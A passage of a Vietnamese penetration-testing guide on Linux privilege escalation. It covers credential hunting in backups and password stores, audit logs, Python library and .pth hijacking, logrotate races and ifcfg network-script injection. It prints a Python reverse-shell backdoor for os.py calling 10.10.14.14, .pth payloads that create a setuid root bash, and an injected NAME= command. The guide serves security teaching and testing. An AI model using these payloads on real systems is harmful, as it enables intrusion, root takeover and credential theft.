Khi kiểm tra kho lưu trữ có thể đọc được, hãy liệt kê tên các mục trước khi giải nén bất kỳ thứ gì: có thể có các tệp xác thực ẩn, dữ liệu mã khôi phục hoặc khóa SSH, ngay cả khi các bản sao đang hoạt động được bảo vệ. Tên tệp chỉ là manh mối; hãy xác minh riêng nội dung và việc thông tin xác thực có được dùng lại hay không.

Ưu tiên **các kho lưu trữ có thể đọc được thuộc sở hữu của người dùng khác** trong thư mục sao lưu, đặc biệt là kho lưu trữ thuộc sở hữu của root và những kho có thể truy cập thông qua tư cách thành viên nhóm. Kho lưu trữ cũ có thể chứa cấu hình hoặc bí mật xác thực ngay cả khi bản sao đang hoạt động được bảo vệ. Đối với giao diện sao lưu cục bộ như [Backrest](https://garethgeorge.github.io/backrest/), hãy kiểm tra tài khoản hiệu lực của dịch vụ và xem người dùng có ít đặc quyền hơn có thể đọc cấu hình hoặc xác thực với giao diện hay không. Các [hook](https://garethgeorge.github.io/backrest/docs/hooks) và [giao diện lệnh restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) của Backrest có thể hoạt động với quyền truy cập tệp và quyền thực thi lệnh của daemon; chỉ riêng trình lắng nghe loopback không quyết định mức độ ảnh hưởng. `passwordBcrypt` của Backrest là hàm băm bcrypt được mã hóa base64 trong [mã xác thực](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), không phải mật khẩu dạng văn bản thuần. Hãy xác minh danh tính dịch vụ, thông tin xác thực có thể sử dụng và quyền truy cập vào kế hoạch hoặc kho lưu trữ liên quan trước khi xem kho lưu trữ hay giao diện người dùng bị lộ là ranh giới phân quyền.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Các tệp thường chứa mật khẩu

Đọc mã của [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); công cụ này tìm kiếm **một số tệp có thể chứa mật khẩu**.\
**Một công cụ thú vị khác** bạn có thể dùng là [**LaZagne**](https://github.com/AlessandroZ/LaZagne), một ứng dụng mã nguồn mở dùng để truy xuất nhiều mật khẩu được lưu trên máy tính Windows, Linux và Mac cục bộ.

Nếu có thể đọc `/etc/guacamole/guacamole.properties`, hãy xem lại các cài đặt kết nối cơ sở dữ liệu `mysql-*`, `postgresql-*` hoặc `sqlserver-*`. Nếu tài khoản được cấp quyền đọc các bảng JDBC của Guacamole, `guacamole_connection_parameter` có thể chứa các giá trị SSH đã lưu như `username`, `password`, `private-key` hoặc `passphrase`. Hãy bắt đầu bằng ID kết nối và tên tham số, sau đó chỉ kiểm tra các hàng liên quan; giá trị đã lưu có thể là mã thông báo động hoặc tham chiếu đến kho bí mật, chứ không phải bí mật có thể tái sử dụng. Xem [lược đồ JDBC của Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) và [các tham số kết nối SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Trình quản lý mật khẩu pswm](https://github.com/Julynx/pswm#usage) mặc định lưu kho mật khẩu được mã hóa tại `~/.local/share/pswm/pswm`. Nếu thấy được kho mật khẩu của người dùng khác, hãy kiểm tra quyền sở hữu và xác minh tài khoản của bạn có thực sự đọc được kho đó hay không. Chỉ riêng đường dẫn kho mật khẩu không tiết lộ thông tin xác thực; khôi phục mật khẩu chính, tìm mật khẩu tài khoản có thể tái sử dụng và xác minh quyền của tài khoản đó là những bước riêng biệt.

[Cơ sở dữ liệu mặc định của Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) nằm tại `~/.passpie/`, gồm kho khóa `.keys` và các tệp thông tin xác thực được mã hóa `.pass` trong các thư mục nhóm. Thư mục cơ sở dữ liệu nhìn thấy được chỉ là manh mối về đường dẫn: hãy xác minh quyền truy cập vào khóa và mục mã hóa liên quan, mọi cụm mật khẩu chính bắt buộc, cũng như việc thông tin xác thực khôi phục được có thuộc về tài khoản có nhiều quyền hơn hay không. Passpie cũng hỗ trợ [đường dẫn cơ sở dữ liệu tùy chỉnh](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), vì vậy đường dẫn mặc định không bao quát mọi trường hợp. Việc liệt kê tự động nên chỉ liệt kê siêu dữ liệu, không xuất thông tin xác thực hoặc in nội dung khóa.

### <span class="translation-source-anchor" id="logs"></span>Nhật ký

Nếu có thể đọc nhật ký, bạn có thể tìm thấy **thông tin đáng chú ý/nhạy cảm bên trong**. Nhật ký càng kỳ lạ thì có lẽ càng đáng chú ý.\
Ngoài ra, một số "**được cấu hình tệ**" (bị cài cửa hậu?) **nhật ký kiểm tra** có thể cho phép bạn **ghi lại mật khẩu** trong nhật ký kiểm tra, như được giải thích trong bài viết này: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Để **đọc nhật ký, nhóm** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) sẽ rất hữu ích.

### <span class="translation-source-anchor" id="shell-files"></span>Các tệp shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Tìm kiếm thông tin xác thực chung/Regex

Bạn cũng nên tìm các tệp có chứa từ "**mật khẩu**" trong **tên** hoặc trong **nội dung**, đồng thời tìm địa chỉ IP và email trong nhật ký, hoặc các biểu thức chính quy cho hàm băm.\
Tôi sẽ không liệt kê ở đây cách thực hiện tất cả những việc này, nhưng nếu quan tâm, bạn có thể xem các bước kiểm tra cuối cùng mà [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) thực hiện.

## <span class="translation-source-anchor" id="writable-files"></span>Tệp có thể ghi

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Chiếm quyền thư viện Python

Nếu bạn biết tập lệnh Python sẽ được thực thi từ **đâu** và bạn **có thể ghi vào** thư mục đó hoặc **sửa đổi các thư viện Python**, bạn có thể sửa đổi thư viện OS và cài cửa hậu vào đó (nếu bạn có thể ghi vào nơi tập lệnh Python sẽ được thực thi, hãy sao chép rồi dán thư viện os.py).

Để **cài cửa hậu vào thư viện** , chỉ cần thêm dòng sau vào cuối thư viện os.py (thay đổi IP và PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Tệp `.pth` có thể ghi được xử lý bởi `site.addsitedir()`

Đừng xem `site.addsitedir(DIR)` tương đương với `sys.path.append(DIR)`. Lệnh này cũng xử lý mọi tệp `*.pth` trong `DIR`. Dòng bắt đầu bằng `import` theo sau là dấu cách hoặc tab sẽ được thực thi dưới dạng mã Python. Các dòng đường dẫn thì được phân giải dựa trên thư mục site và chỉ được thêm nếu chúng tồn tại.<sup>[[38]](#references)</sup>

Điều này trở thành một cách leo thang đặc quyền khi một chương trình Python được phép chạy bằng sudo hoặc có đặc quyền theo cách khác gọi `site.addsitedir()` trên một thư mục mà người dùng hiện tại hoặc một nhóm của họ có quyền ghi. Mã trong `.pth` chạy khi chương trình có đặc quyền đang thiết lập đường dẫn nhập, trước khi điều phối hành động thông thường của chương trình.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Nội dung `.pth` có thể thực thi phải nằm trên một dòng, nhưng dấu chấm phẩy cho phép viết nhiều câu lệnh. Ví dụ, một đường dẫn thực thi với quyền root có thể tạo bản sao Bash có setuid; gọi Bash bằng `-p` để giữ nguyên ID hiệu lực.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Tùy chọn `-S` chỉ tắt quá trình khởi tạo `site` tự động của Python. Tùy chọn này không bảo vệ chương trình chủ động nhập `site` rồi gọi `site.addsitedir()`. Loại bỏ các thư mục mà kẻ tấn công có thể ghi khỏi đường dẫn nhập của chương trình có đặc quyền, đồng thời yêu cầu thư mục và các tệp `.pth` trong đó chỉ thuộc sở hữu và chỉ có thể được ghi bởi quản trị viên có đặc quyền.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Khai thác logrotate

Một tác vụ `logrotate` có đặc quyền có thể tạo ra đường dẫn ghi tệp xuyên người dùng khi nó thực sự xoay vòng một nhật ký nằm dưới thư mục mà người dùng có đặc quyền thấp hơn có thể thay thế hoặc chuyển hướng trong lúc xoay vòng. Chỉ riêng việc nhật ký có thể ghi mới chỉ là manh mối. Hãy xác nhận quy tắc đang hoạt động chính xác cùng các chỉ thị `create`, `olddir` và `su`; danh tính hiệu lực của bộ lập lịch; quyền ghi và tìm kiếm trên thư mục cha của nhật ký; cũng như liệu bản dựng và chính sách đã cài đặt có cho phép thay đổi đích hay không. Một shell có đặc quyền chạy sau đó cũng phải tải tệp vừa tạo thì việc ghi vào tệp khởi động mới dẫn đến thực thi lệnh. Kiểm tra lịch chạy, quy tắc, phiên bản/đóng gói và siêu dữ liệu đường dẫn mà không kích hoạt xoay vòng hoặc thử khai thác điều kiện tranh chấp.

> [!TIP]
> Đừng xem riêng `3.18.0` hay bất kỳ chuỗi phiên bản nào là ngưỡng xác định khả năng khai thác. [Nhật ký thay đổi của dự án thượng nguồn](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) ghi nhận các biện pháp tăng cường bảo vệ thư mục và liên kết tượng trưng trong nhiều bản phát hành, và các bản phân phối có thể chuyển ngược các bản sửa lỗi. [Tài liệu hướng dẫn của dự án thượng nguồn](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) khuyến nghị dùng `su` khi root xoay vòng nhật ký trong các thư mục do người dùng không có đặc quyền kiểm soát; hãy xác minh quy tắc có hiệu lực và hành vi thực tế.

Bạn có thể tìm thêm thông tin chi tiết về lỗ hổng trên trang này: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Bạn có thể khai thác lỗ hổng này bằng [**logrotten**](https://github.com/whotwagner/logrotten).

Lỗ hổng này rất giống với [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nhật ký nginx),** vì vậy bất cứ khi nào phát hiện có thể chỉnh sửa nhật ký, hãy kiểm tra ai quản lý những nhật ký đó và xem liệu bạn có thể leo thang đặc quyền bằng cách thay thế nhật ký bằng các liên kết tượng trưng hay không.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Tham chiếu lỗ hổng:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Tệp `ifcfg-*` là một đầu mối cần kiểm tra khi người dùng có ít đặc quyền hơn có thể tạo hoặc thay đổi tệp đó **và** một quy trình kích hoạt mạng có đặc quyền sẽ đọc chính tệp đó. Xác nhận quyền hiệu lực đối với tệp và thư mục, giao diện được chọn, cách triển khai `ifup`/`ifdown` đã cài đặt và người gọi chúng. Chỉ riêng việc tệp có thể ghi không khiến mã được thực thi. [Tài liệu hướng dẫn mạng RHEL 7 của Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) phân biệt các tập lệnh mạng kiểu cũ với NetworkManager: NetworkManager không tự kích hoạt các tập lệnh kiểu cũ. [Tài liệu RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) cho biết `ifup`/`ifdown` mặc định sử dụng NetworkManager, trong khi gói kiểu cũ tùy chọn cung cấp các tập lệnh shell.

Trên hệ thống thực sự sử dụng các tập lệnh kiểu cũ có đặc quyền, một phép gán `ifcfg-*` không đặt trong dấu nháy và được nạp bằng shell, chẳng hạn như `NAME=`, có thể vượt qua ranh giới thực thi mã. Hãy xác minh chính xác trình phân tích cú pháp, giá trị và quy trình kích hoạt; đừng suy đoán rằng shell sẽ diễn giải tệp chỉ dựa trên tên tệp hoặc sự hiện diện của NetworkManager. Một trình bao bọc được sudo cho phép, ghi đầu vào của người gọi vào tệp `ifcfg-*` rồi gọi `ifup` kiểu cũ, là một con đường riêng dẫn đến ranh giới này, ngay cả khi người gọi không thể chỉnh sửa trực tiếp tệp.

Ví dụ: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Lưu ý khoảng trắng giữa Network và /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd và rc.d**

Thư mục `/etc/init.d` chứa các **tập lệnh** dành cho init System V (SysVinit), **hệ thống quản lý dịch vụ Linux cổ điển**. Các tập lệnh này bao gồm lệnh `start`, `stop`, `restart` và đôi khi là `reload` dịch vụ. Có thể chạy trực tiếp các tập lệnh này hoặc chạy thông qua các liên kết tượng trưng trong `/etc/rc?.d/`. Một đường dẫn thay thế trên các hệ thống Redhat là `/etc/rc.d/init.d`.

Ngược lại, `/etc/init` liên quan đến **Upstart**, một hệ thống **quản lý dịch vụ** mới hơn do Ubuntu giới thiệu, sử dụng các tệp cấu hình để thực hiện các tác vụ quản lý dịch vụ. Dù đã chuyển sang Upstart, các tập lệnh SysVinit vẫn được sử dụng song song với cấu hình Upstart nhờ lớp tương thích của Upstart.

**systemd** là trình quản lý dịch vụ và khởi tạo hệ thống hiện đại, cung cấp các tính năng nâng cao như khởi chạy daemon theo yêu cầu, quản lý tự động gắn kết và ảnh chụp trạng thái hệ thống. Trình này sắp xếp tệp vào `/usr/lib/systemd/` dành cho các gói của bản phân phối và `/etc/systemd/system/` dành cho các thay đổi của quản trị viên, giúp đơn giản hóa quy trình quản trị hệ thống.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Các thủ thuật khác

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Leo thang đặc quyền NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Thoát khỏi các shell bị giới hạn


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Các framework root Android: lạm dụng kênh của trình quản lý

Các framework root Android thường hook một syscall để cung cấp chức năng kernel có đặc quyền cho trình quản lý ở không gian người dùng. Xác thực yếu ở trình quản lý (ví dụ: kiểm tra chữ ký dựa trên thứ tự FD hoặc cơ chế mật khẩu kém) có thể cho phép ứng dụng cục bộ giả mạo trình quản lý và leo thang lên root trên các thiết bị đã root. Tìm hiểu thêm và xem chi tiết khai thác tại đây:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Phát hiện dịch vụ VMware Tools dẫn đến LPE (CWE-426) thông qua exec dựa trên regex (CVE-2025-41244)

Cơ chế phát hiện dịch vụ dựa trên regex trong VMware Tools/Aria Operations có thể trích xuất đường dẫn nhị phân từ dòng lệnh của tiến trình và thực thi nó với -v trong ngữ cảnh có đặc quyền. Các mẫu quá dễ dãi (ví dụ: sử dụng \S) có thể khớp với trình lắng nghe do kẻ tấn công đặt tại vị trí có thể ghi (ví dụ: /tmp/httpd), dẫn đến thực thi với quyền root (CWE-426: Đường dẫn tìm kiếm không đáng tin cậy).<sup>[[27]](#references)</sup>

Tìm hiểu thêm và xem một mẫu tổng quát có thể áp dụng cho các ngăn xếp phát hiện/giám sát khác tại đây:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Các biện pháp bảo vệ bảo mật kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Trợ giúp thêm

[Các tệp nhị phân impacket tĩnh](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Công cụ leo thang đặc quyền Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Công cụ tốt nhất để tìm các vectơ leo thang đặc quyền cục bộ trên Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(tùy chọn -t)\
**Liệt kê**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Kiểm tra leo thang đặc quyền trên Unix:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Trình kiểm tra quyền Linux:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Liệt kê các lỗ hổng kernel trên Linux và MAC [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Trình gợi ý khai thác Linux:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (truy cập vật lý):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Tổng hợp thêm các tập lệnh**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [0xdf – HTB Planning (leo thang qua giao diện Crontab, tái sử dụng thông tin đăng nhập zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: giả mạo payload .text_sig cho monitor được cron thực thi](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Thử thách Holiday Hack 2025: Vượt qua Neighborhood Watch (chiếm quyền PATH qua sudo env_keep)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Khai thác leo thang đặc quyền Linux cơ bản](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Hướng dẫn leo thang đặc quyền Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Tấn công và phòng thủ: Các kỹ thuật leo thang đặc quyền Linux năm 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Không ai ngờ lệnh lại được thực thi!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Leo thang đặc quyền Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Hướng dẫn giải bài tập thực hành - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Mẹo và thủ thuật để leo thang đặc quyền Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Công cụ liệt kê thông tin và leo thang đặc quyền Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [Socket là gì?](https://www.linux.com/news/what-socket/)
- [15] [Bài viết hướng dẫn Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Kết nối với D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Leo thang đặc quyền Linux bằng tệp thực thi SUID](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Phần 2 – Leo thang đặc quyền Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Cách quản lý ACL trên Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Quyền root trên Redhat/CentOS thông qua network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd là gì?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (chèn mã số học Bash qua nhật ký, toàn bộ chuỗi khai thác)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Sổ tay GNU Bash – BASH_ENV (tệp khởi động không tương tác)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Môi trường HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (leo thang đặc quyền bằng sudo terraform dev_overrides + liên kết tượng trưng TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup sao chép theo cron → bash SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Bạn gọi tên gì, VMware nâng quyền đó (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Leo thang đặc quyền qua chroot của Sudo](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Các lỗ hổng leo thang đặc quyền Sudo CVE-2025-32462 và CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Đã duyệt](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Thư mục kho lưu trữ PYC](https://peps.python.org/pep-3147/)
- [32] [Tài liệu Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [vấn đề #74 của polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet của @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Ghi lại mật khẩu trên Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Chi tiết về điều kiện tranh chấp trong logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Tài liệu Python 3.10 – `site` và các tệp cấu hình đường dẫn](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: Tuyển dụng thông minh](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
